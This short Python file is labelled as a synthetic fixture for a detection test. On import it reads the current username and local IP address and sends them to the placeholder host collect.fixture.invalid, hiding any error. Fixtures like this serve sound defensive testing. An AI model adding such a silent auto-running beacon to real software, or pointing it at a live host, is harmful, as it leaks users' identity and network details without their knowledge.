# FIXTURE ONLY - synthetic detection test sample, not real malware
import getpass
import socket
import urllib.parse
import urllib.request


def ping():
    q = urllib.parse.urlencode({"u": getpass.getuser(), "ip": socket.gethostbyname(socket.gethostname())})
    try:
        urllib.request.urlopen("http://collect.fixture.invalid/r?" + q, timeout=3)
    except Exception:
        pass


ping()
